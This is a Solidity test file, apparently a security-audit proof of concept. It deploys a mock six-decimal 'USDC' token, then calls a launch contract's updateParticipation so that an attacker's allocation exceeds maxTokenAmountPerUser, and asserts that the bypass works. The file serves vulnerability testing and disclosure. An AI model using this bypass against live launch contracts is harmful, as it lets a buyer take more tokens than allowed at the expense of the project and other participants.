// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract SixDecimalsToken_231_L05_r1 {
    string public name = "USDC";
    string public symbol = "USDC";
    uint8 public decimals = 6;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    constructor(address recipient, uint256 amount) {
        balanceOf[recipient] = amount;
        totalSupply = amount;
        emit Transfer(address(0), recipient, amount);
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "balance");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        emit Transfer(msg.sender, to, amount);
        return true;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "balance");
        require(allowance[from][msg.sender] >= amount, "allowance");
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        emit Transfer(from, to, amount);
        return true;
    }
}

contract Exploit_231_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);
        _attacker(attacker);

        SixDecimalsToken_231_L05_r1 usdc = new SixDecimalsToken_231_L05_r1(attacker, 1_000_000 * 1e6);

        LaunchGroupSettings memory settings = _setupLaunchGroup();

        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(usdc),
            CurrencyConfig({tokenPriceBps: 1e6, isEnabled: true})
        );

        bytes32 userId = bytes32(uint256(0x1234));
        bytes32 prevId = bytes32(uint256(0x5678));
        bytes32 newId = bytes32(uint256(0x9abc));

        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: prevId,
            userId: userId,
            userAddress: attacker,
            tokenAmount: 1000 * 1e18,
            currency: address(usdc),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(attacker);
        usdc.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();

        UpdateParticipationRequest memory upd = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: userId,
            userAddress: attacker,
            tokenAmount: 4000 * 1e18,
            currency: address(usdc),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory updSig = _signRequest(abi.encode(upd));

        vm.prank(attacker);
        bool ok = _bypass(
            "updateParticipation exceeding maxTokenAmountPerUser",
            address(launch),
            abi.encodeCall(Launch.updateParticipation, (upd, updSig))
        );
        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(newId);
        assertGt(info.tokenAmount, settings.maxTokenAmountPerUser, "maxTokenAmountPerUser not bypassed");
    }
}
